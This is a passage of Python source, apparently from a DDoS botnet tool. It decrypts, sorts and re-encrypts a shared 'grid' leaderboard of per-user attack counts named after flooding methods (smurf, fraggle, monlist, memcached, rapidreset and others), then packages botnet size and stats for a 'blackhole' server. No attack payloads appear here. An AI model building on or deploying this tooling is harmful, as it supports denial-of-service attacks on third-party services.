                                    grid_spray = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_spray = nodec_num
                            else:
                                grid_spray = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        else:
                            grid_spray = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not spray present
                            self.decrypt(grid_key, grid_spray)
                            if self.decryptedtext:
                                try:
                                    grid_spray = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_spray = nodec_num
                            else:
                                grid_spray = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        if version > 17 or version == 17 or version == 16 or version == 15:
                            grid_smurf = m[12] # smurf
                            self.decrypt(grid_key, grid_smurf)
                            if self.decryptedtext:
                                try:
                                    grid_smurf = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_smurf = nodec_num
                            else:
                                grid_smurf = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        else:
                            grid_smurf = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not smurf present
                            self.decrypt(grid_key, grid_smurf)
                            if self.decryptedtext:
                                try:
                                    grid_smurf = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_smurf = nodec_num
                            else:
                                grid_smurf = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        if version > 17 or version == 17 or version == 16 or version == 15:   
                            grid_xmas = m[13] # xmas
                            self.decrypt(grid_key, grid_xmas)
                            if self.decryptedtext:
                                try:
                                    grid_xmas = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_xmas = nodec_num
                            else:
                                grid_xmas = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        else:
                            grid_xmas = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not xmas present
                            self.decrypt(grid_key, grid_xmas)
                            if self.decryptedtext:
                                try:
                                    grid_xmas = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_xmas = nodec_num
                            else:
                                grid_xmas = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        if version > 17 or version == 17 or version == 16:   
                            grid_nuke = m[14] # nuke
                            self.decrypt(grid_key, grid_nuke)
                            if self.decryptedtext:
                                try:
                                    grid_nuke = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_nuke = nodec_num
                            else:
                                grid_nuke = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        else:
                            grid_nuke = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not nuke present
                            self.decrypt(grid_key, grid_nuke)
                            if self.decryptedtext:
                                try:
                                    grid_nuke = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_nuke = nodec_num
                            else:
                                grid_nuke = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        if version > 17 or version == 17: 
                            grid_tachyon = m[15] # tachyon
                            self.decrypt(grid_key, grid_tachyon)
                            if self.decryptedtext:
                                try:
                                    grid_tachyon = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_tachyon = nodec_num
                            else:
                                grid_tachyon = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer  
                        else:
                            grid_tachyon = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not tachyon present
                            self.decrypt(grid_key, grid_tachyon)
                            if self.decryptedtext: 
                                try:
                                    grid_tachyon = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_tachyon = nodec_num
                            else:
                                grid_tachyon = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        if version > 17: # current version = 26
                            grid_monlist = m[16] # monlist
                            self.decrypt(grid_key, grid_monlist)
                            if self.decryptedtext:
                                try:
                                    grid_monlist = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_monlist = nodec_num
                            else:
                                grid_monlist = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer 
                            grid_fraggle = m[17] # fraggle
                            self.decrypt(grid_key, grid_fraggle)
                            if self.decryptedtext:
                                try:
                                    grid_fraggle = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_fraggle = nodec_num
                            else:
                                grid_fraggle = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer 
                            grid_sniper = m[18] # sniper
                            self.decrypt(grid_key, grid_sniper)
                            if self.decryptedtext:
                                try:
                                    grid_sniper = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_sniper = nodec_num
                            else:
                                grid_sniper = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer 
                            grid_ufoack = m[19] # ufoack
                            self.decrypt(grid_key, grid_ufoack)
                            if self.decryptedtext:
                                try:
                                    grid_ufoack = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_ufoack = nodec_num
                            else:
                                grid_ufoack = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_uforst = m[20] # uforst
                            self.decrypt(grid_key, grid_uforst)
                            if self.decryptedtext:
                                try:
                                    grid_uforst = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_uforst = nodec_num
                            else:
                                grid_uforst = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer 
                            grid_droper = m[21] # droper
                            self.decrypt(grid_key, grid_droper)
                            if self.decryptedtext:
                                try:
                                    grid_droper = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_droper = nodec_num
                            else:
                                grid_droper = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_overlap = m[22] # overlap
                            self.decrypt(grid_key, grid_overlap)
                            if self.decryptedtext:
                                try:
                                    grid_overlap = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_overlap = nodec_num
                            else:
                                grid_overlap = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer 
                            grid_pinger = m[23] # pinger
                            self.decrypt(grid_key, grid_pinger)
                            if self.decryptedtext:
                                try:
                                    grid_pinger = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_pinger = nodec_num
                            else:
                                grid_pinger = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_ufoudp = m[24] # ufoudp
                            self.decrypt(grid_key, grid_ufoudp)
                            if self.decryptedtext:
                                try:
                                    grid_ufoudp = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_ufoudp = nodec_num
                            else:
                                grid_ufoudp = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer 
                        else:
                            grid_monlist = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not monlist present
                            self.decrypt(grid_key, grid_monlist)
                            if self.decryptedtext:
                                try:
                                    grid_monlist = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_monlist = nodec_num
                            else:
                                grid_monlist = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_fraggle = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not fraggle present
                            self.decrypt(grid_key, grid_fraggle)
                            if self.decryptedtext:
                                try:
                                    grid_fraggle = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_fraggle = nodec_num
                            else:
                                grid_fraggle = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_sniper = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not sniper present
                            self.decrypt(grid_key, grid_sniper)
                            if self.decryptedtext:
                                try:
                                    grid_sniper = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_sniper = nodec_num
                            else:
                                grid_sniper = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_ufoack = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not ufoack present
                            self.decrypt(grid_key, grid_ufoack)
                            if self.decryptedtext:
                                try:
                                    grid_ufoack = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_ufoack = nodec_num
                            else:
                                grid_ufoack = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_uforst = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not uforst present
                            self.decrypt(grid_key, grid_uforst)
                            if self.decryptedtext:
                                try:
                                    grid_uforst = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_uforst = nodec_num
                            else:
                                grid_uforst = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_droper = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not droper present
                            self.decrypt(grid_key, grid_droper)
                            if self.decryptedtext:
                                try:
                                    grid_droper = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_droper = nodec_num
                            else:
                                grid_droper = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_overlap = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not overlap present
                            self.decrypt(grid_key, grid_overlap)
                            if self.decryptedtext:
                                try:
                                    grid_overlap = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_overlap = nodec_num
                            else:
                                grid_overlap = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_pinger = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not pinger present
                            self.decrypt(grid_key, grid_pinger)
                            if self.decryptedtext:
                                try:
                                    grid_pinger = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_pinger = nodec_num
                            else:
                                grid_pinger = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                            grid_ufoudp = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not ufoudp present
                            self.decrypt(grid_key, grid_ufoudp)
                            if self.decryptedtext:
                                try:
                                    grid_ufoudp = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_ufoudp = nodec_num
                            else:
                                grid_ufoudp = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        if version > 17:
                            grid_contact = m[25] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer      
                            grid_id = m[26] # id
                        elif version == 17:
                            grid_contact = m[16] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer      
                            grid_id = m[17] # id 
                        elif version == 16:
                            grid_contact = m[15] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer      
                            grid_id = m[16] # id 
                        elif version == 15:
                            grid_contact = m[14] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer      
                            grid_id = m[15] # id 
                        elif version == 12:
                            grid_contact = m[11] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer      
                            grid_id = m[12] # id     
                        elif version == 11:
                            grid_contact = m[10] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer      
                            grid_id = m[11] # id 
                        elif version == 10:
                            grid_contact = m[9] # contact
                            self.decrypt(grid_key, grid_contact)
                            if self.decryptedtext:
                                grid_contact = self.decryptedtext
                            else:
                                grid_contact = nodec_text
                            self.decryptedtext = "" # clean decryptedtext buffer      
                            grid_id = m[10] # id 
                        else: 
                            grid_contact = nodec_text
                            grid_id = '6666666666666666666666666666666666666' # fake id
                        grid_items.append([str(grid_nickname),int(grid_ranking),int(grid_totalchargo),int(grid_dorking),int(grid_transferred),int(grid_maxchargo),int(grid_missions),int(grid_attacks),int(grid_loic),int(grid_loris),int(grid_ufosyn),int(grid_spray),int(grid_smurf),int(grid_xmas),int(grid_nuke),int(grid_tachyon),int(grid_monlist),int(grid_fraggle),int(grid_sniper),int(grid_ufoack),int(grid_uforst),int(grid_droper),int(grid_overlap),int(grid_pinger),int(grid_ufoudp),str(grid_contact),str(grid_id)])
                if grid_filter == "nickname":
                    grid_items=sorted(grid_items,key=lambda x:x[0]) # sorted by nickname
                elif grid_filter == "ranking": 
                    grid_items=sorted(grid_items,key=lambda x:x[1]) # sorted by ranking
                elif grid_filter == "chargo":
                    grid_items=sorted(grid_items,key=lambda x:x[2]) # sorted by totalchargo 
                elif grid_filter == "dorking":
                    grid_items=sorted(grid_items,key=lambda x:x[3]) # sorted by dorking
                elif grid_filter == "transferred":
                    grid_items=sorted(grid_items,key=lambda x:x[4]) # sorted by transferred
                elif grid_filter == "maxchargo":
                    grid_items=sorted(grid_items,key=lambda x:x[5]) # sorted by maxchargo
                elif grid_filter == "missions":
                    grid_items=sorted(grid_items,key=lambda x:x[6]) # sorted by missions
                elif grid_filter == "attacks":
                    grid_items=sorted(grid_items,key=lambda x:x[7]) # sorted by attacks
                elif grid_filter == "loic":
                    grid_items=sorted(grid_items,key=lambda x:x[8]) # sorted by loic
                elif grid_filter == "loris":
                    grid_items=sorted(grid_items,key=lambda x:x[9]) # sorted by loris
                elif grid_filter == "ufosyn":
                    grid_items=sorted(grid_items,key=lambda x:x[10]) # sorted by ufosyn
                elif grid_filter == "spray":
                    grid_items=sorted(grid_items,key=lambda x:x[11]) # sorted by spray
                elif grid_filter == "smurf":
                    grid_items=sorted(grid_items,key=lambda x:x[12]) # sorted by smurf
                elif grid_filter == "xmas":
                    grid_items=sorted(grid_items,key=lambda x:x[13]) # sorted by xmas
                elif grid_filter == "nuke":
                    grid_items=sorted(grid_items,key=lambda x:x[14]) # sorted by nuke
                elif grid_filter == "tachyon":
                    grid_items=sorted(grid_items,key=lambda x:x[15]) # sorted by tachyon
                elif grid_filter == "monlist":
                    grid_items=sorted(grid_items,key=lambda x:x[16]) # sorted by monlist
                elif grid_filter == "fraggle":
                    grid_items=sorted(grid_items,key=lambda x:x[17]) # sorted by fraggle
                elif grid_filter == "sniper":
                    grid_items=sorted(grid_items,key=lambda x:x[18]) # sorted by sniper
                elif grid_filter == "ufoack":
                    grid_items=sorted(grid_items,key=lambda x:x[19]) # sorted by ufoack
                elif grid_filter == "uforst":
                    grid_items=sorted(grid_items,key=lambda x:x[20]) # sorted by uforst
                elif grid_filter == "droper":
                    grid_items=sorted(grid_items,key=lambda x:x[21]) # sorted by droper
                elif grid_filter == "overlap":
                    grid_items=sorted(grid_items,key=lambda x:x[22]) # sorted by overlap
                elif grid_filter == "pinger":
                    grid_items=sorted(grid_items,key=lambda x:x[23]) # sorted by pinger
                elif grid_filter == "ufoudp":
                    grid_items=sorted(grid_items,key=lambda x:x[24]) # sorted by ufoudp
                elif grid_filter == "contact":
                    grid_items=sorted(grid_items,key=lambda x:x[25]) # sorted by contact
                else:
                    grid_items=sorted(grid_items,key=lambda x:x[6]) # sorted by missions (default)
                for i in grid_items:
                    grid_nickname = str(i[0])
                    self.encrypt(grid_key, grid_nickname)
                    if self.encryptedtext:
                        grid_nickname = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_ranking = str(i[1])
                    self.encrypt(grid_key, grid_ranking)
                    if self.encryptedtext:
                        grid_ranking = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_totalchargo = str(i[2])
                    self.encrypt(grid_key, grid_totalchargo)
                    if self.encryptedtext:
                        grid_totalchargo = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_dorking = str(i[3])
                    self.encrypt(grid_key, grid_dorking)
                    if self.encryptedtext:
                        grid_dorking = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_transferred = str(i[4])
                    self.encrypt(grid_key, grid_transferred)
                    if self.encryptedtext:
                        grid_transferred = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_maxchargo = str(i[5])
                    self.encrypt(grid_key, grid_maxchargo)
                    if self.encryptedtext:
                        grid_maxchargo = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_missions = str(i[6])
                    self.encrypt(grid_key, grid_missions)
                    if self.encryptedtext:
                        grid_missions = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_attacks = str(i[7])
                    self.encrypt(grid_key, grid_attacks)
                    if self.encryptedtext:
                        grid_attacks = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_loic = str(i[8])
                    self.encrypt(grid_key, grid_loic)
                    if self.encryptedtext:
                        grid_loic = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_loris = str(i[9])
                    self.encrypt(grid_key, grid_loris)
                    if self.encryptedtext:
                        grid_loris = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_ufosyn = str(i[10])
                    self.encrypt(grid_key, grid_ufosyn)
                    if self.encryptedtext:
                        grid_ufosyn = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_spray = str(i[11])
                    self.encrypt(grid_key, grid_spray)
                    if self.encryptedtext:
                        grid_spray = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_smurf = str(i[12])
                    self.encrypt(grid_key, grid_smurf)
                    if self.encryptedtext:
                        grid_smurf = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_xmas = str(i[13])
                    self.encrypt(grid_key, grid_xmas)
                    if self.encryptedtext:
                        grid_xmas = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_nuke = str(i[14])
                    self.encrypt(grid_key, grid_nuke)
                    if self.encryptedtext:
                        grid_nuke = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_tachyon = str(i[15])
                    self.encrypt(grid_key, grid_tachyon)
                    if self.encryptedtext:
                        grid_tachyon = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_monlist = str(i[16])
                    self.encrypt(grid_key, grid_monlist)
                    if self.encryptedtext:
                        grid_monlist = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_fraggle = str(i[17])
                    self.encrypt(grid_key, grid_fraggle)
                    if self.encryptedtext:
                        grid_fraggle = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_sniper = str(i[18])
                    self.encrypt(grid_key, grid_sniper)
                    if self.encryptedtext:
                        grid_sniper = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_ufoack = str(i[19])
                    self.encrypt(grid_key, grid_ufoack)
                    if self.encryptedtext:
                        grid_ufoack = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_uforst = str(i[20])
                    self.encrypt(grid_key, grid_uforst)
                    if self.encryptedtext:
                        grid_uforst = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_droper = str(i[21])
                    self.encrypt(grid_key, grid_droper)
                    if self.encryptedtext:
                        grid_droper = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_overlap = str(i[22])
                    self.encrypt(grid_key, grid_overlap)
                    if self.encryptedtext:
                        grid_overlap = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_pinger = str(i[23])
                    self.encrypt(grid_key, grid_pinger)
                    if self.encryptedtext:
                        grid_pinger = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_ufoudp = str(i[24])
                    self.encrypt(grid_key, grid_ufoudp)
                    if self.encryptedtext:
                        grid_ufoudp = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_contact = str(i[25])
                    self.encrypt(grid_key, grid_contact)
                    if self.encryptedtext:
                        grid_contact = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    grid_id = str(i[26]) # id (plain id)
                    l = str(grid_nickname) + "#?#" + str(grid_ranking) + "#?#" + str(grid_totalchargo) + "#?#" + str(grid_dorking) + "#?#" + str(grid_transferred) + "#?#" + str(grid_maxchargo) + "#?#" + str(grid_missions) + "#?#" + str(grid_attacks) + "#?#" + str(grid_loic) + "#?#" + str(grid_loris) + "#?#" + str(grid_ufosyn) + "#?#" + str(grid_spray) + "#?#" + str(grid_smurf)+ "#?#" + str(grid_xmas) + "#?#" + str(grid_nuke) + "#?#" + str(grid_tachyon) + "#?#" + str(grid_monlist) + "#?#" + str(grid_fraggle) + "#?#" + str(grid_sniper) + "#?#" + str(grid_ufoack) + "#?#" + str(grid_uforst) + "#?#" + str(grid_droper) + "#?#" + str(grid_overlap) + "#?#" + str(grid_pinger) + "#?#" + str(grid_ufoudp) + "#?#" + str(grid_contact) + "#?#" + str(grid_id)
                    _grid_out.append(l)
                self._filter_rewrite(self.grid_file, _grid_out, _original_grid)
            except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                pass
        if page == "/cmd_grid_filter_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_grid_filter_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_transfer_grid":
            self.pages["/cmd_transfer_grid"] = "<pre>Waiting for 'blackhole' connection...</pre>"
            blackhole_ip = pGet["grid_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                grid_key = pGet["grid_key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                grid_key = ""
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            if grid_key != "": # stream creation + encryption + package send
                try:
                    grid_json_file = open(self.mothership_gridcfg_file, "r") # extract grid profile conf
                    grid_data = json.load(grid_json_file)
                    grid_json_file.close()
                    stats_json_file = open(self.mothership_stats_file, "r") # extract mothership stats
                    stats_data = json.load(stats_json_file)
                    stats_json_file.close()
                    nickname = grid_data["grid_nick"].encode('utf-8')
                    self.encrypt(grid_key, nickname)
                    if self.encryptedtext:
                        nickname = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer   
                    ranking = self.ranking
                    if ranking == "Rookie":
                        ranking = 1
                    elif ranking == "Mercenary":
                        ranking = 2
                    elif ranking == "Bandit":
                        ranking = 3
                    elif ranking == "UFOmmander!":
                        ranking = 4
                    elif ranking == "UFOl33t!":
                        ranking = 5      
                    else:
                        ranking = 1
                    self.encrypt(grid_key, str(ranking))
                    if self.encryptedtext:
                        ranking = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer   
                    chargo = self.total_botnet
                    self.encrypt(grid_key, str(chargo))
                    if self.encryptedtext:
                        chargo = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    dorking = stats_data["scanner"]
                    self.encrypt(grid_key, str(dorking))
                    if self.encryptedtext:
                        dorking = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    transferred = stats_data["transferred"]
                    self.encrypt(grid_key, str(transferred))
                    if self.encryptedtext:
                        transferred = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    max_chargo = stats_data["max_chargo"]
                    self.encrypt(grid_key, str(max_chargo))
                    if self.encryptedtext:
                        max_chargo = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    missions = stats_data["missions"]
                    self.encrypt(grid_key, str(missions))
                    if self.encryptedtext:
                        missions = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    attacks = stats_data["completed"]
                    self.encrypt(grid_key, str(attacks))
                    if self.encryptedtext:
                        attacks = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    loic = stats_data["loic"]
                    self.encrypt(grid_key, str(loic))
                    if self.encryptedtext:
                        loic = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    loris = stats_data["loris"]
                    self.encrypt(grid_key, str(loris))
                    if self.encryptedtext:
                        loris = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    ufosyn = stats_data["ufosyn"]
                    self.encrypt(grid_key, str(ufosyn))
                    if self.encryptedtext:
                        ufosyn = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    spray = stats_data["spray"]
                    self.encrypt(grid_key, str(spray))
                    if self.encryptedtext:
                        spray = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    smurf = stats_data["smurf"]
                    self.encrypt(grid_key, str(smurf))
                    if self.encryptedtext:
                        smurf = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    xmas = stats_data["xmas"]
                    self.encrypt(grid_key, str(xmas))
                    if self.encryptedtext:
                        xmas = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    nuke = stats_data["nuke"]
                    self.encrypt(grid_key, str(nuke))
                    if self.encryptedtext:
                        nuke = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    tachyon = stats_data["tachyon"]
                    self.encrypt(grid_key, str(tachyon))
                    if self.encryptedtext:
                        tachyon = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    monlist = stats_data["monlist"]
                    self.encrypt(grid_key, str(monlist))
                    if self.encryptedtext:
                        monlist = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    fraggle = stats_data["fraggle"]
                    self.encrypt(grid_key, str(fraggle))
                    if self.encryptedtext:
                        fraggle = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    sniper = stats_data["sniper"]
                    self.encrypt(grid_key, str(sniper))
                    if self.encryptedtext:
                        sniper = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    ufoack = stats_data["ufoack"]
                    self.encrypt(grid_key, str(ufoack))
                    if self.encryptedtext:
                        ufoack = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    uforst = stats_data["uforst"]
                    self.encrypt(grid_key, str(uforst))
                    if self.encryptedtext:
                        uforst = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    droper = stats_data["droper"]
                    self.encrypt(grid_key, str(droper))
                    if self.encryptedtext:
                        droper = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    overlap = stats_data["overlap"]
                    self.encrypt(grid_key, str(overlap))
                    if self.encryptedtext:
                        overlap = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    pinger = stats_data["pinger"]
                    self.encrypt(grid_key, str(pinger))
                    if self.encryptedtext:
                        pinger = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    ufoudp = stats_data["ufoudp"]
                    self.encrypt(grid_key, str(ufoudp))
                    if self.encryptedtext:
                        ufoudp = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    _new_vals = {}
                    for _name in ('memcached','chargen','cldap','ssdp','qotd','tftp','wsdisco','coap','mssql','arms','plex','netbios','ripv1','middlebox','slowread','goldeneye','rapidreset','finflood'):
                        _v = stats_data.get(_name, 0)
                        self.encrypt(grid_key, str(_v))
                        _new_vals[_name] = self.encryptedtext if self.encryptedtext else _v
                        self.encryptedtext = ""
                    contact = grid_data["grid_contact"].encode('utf-8')
                    self.encrypt(grid_key, str(contact))
                    if self.encryptedtext:
                        contact = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    id = grid_data["grid_token"] #  plain text
